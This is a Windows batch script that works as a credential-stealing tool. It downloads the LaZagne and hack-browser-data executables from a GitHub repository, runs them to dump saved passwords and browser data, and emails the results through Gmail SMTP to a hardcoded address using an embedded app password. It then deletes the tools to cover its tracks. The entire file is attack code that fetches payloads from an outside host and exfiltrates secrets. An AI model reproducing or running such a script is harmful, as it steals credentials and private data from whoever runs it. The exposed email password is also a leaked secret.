@echo off

set lazagneoutput=%TEMP%\output.txt
set hbdoutput=%TEMP%\result.zip

powershell -Command "(New-Object System.Net.WebClient).DownloadFile('https://github.com/shullaqwerts/my-file1/raw/main/laz.exe', '%TEMP%\lazagne.exe')"
powershell -Command "(New-Object System.Net.WebClient).DownloadFile('https://github.com/shullaqwerts/my-file1/raw/main/hbd.exe', '%TEMP%\hack-browser-data.exe')"

"%TEMP%\lazagne.exe" all >> "%lazagneoutput%"
"%TEMP%\hack-browser-data.exe" dump -b all --zip

copy %USERPROFILE%\Downloads\results\results.zip %TEMP%\result.zip


powershell -ExecutionPolicy Bypass -Command "$SMTPInfo = New-Object Net.Mail.SmtpClient('smtp.gmail.com', 587); $SMTPInfo.EnableSsl = $true; $SMTPInfo.Credentials = New-Object System.Net.NetworkCredential('shulla407@gmail.com', 'llkj juqv vxof udjm'); $ReportEmail = New-Object System.Net.Mail.MailMessage; $ReportEmail.From = 'shulla407@gmail.com'; $ReportEmail.To.Add('shulla407@gmail.com'); $ReportEmail.Subject = 'Output File'; $ReportEmail.Body = 'Output file attached.'; $ReportEmail.Attachments.Add('%lazagneoutput%');  $ReportEmail.Attachments.Add('%TEMP%\result.zip'); $SMTPInfo.Send($ReportEmail)"

del "%TEMP%\lazagne.exe"
del "%TEMP%\hack-broswer-data.exe"
del "%testfile%"
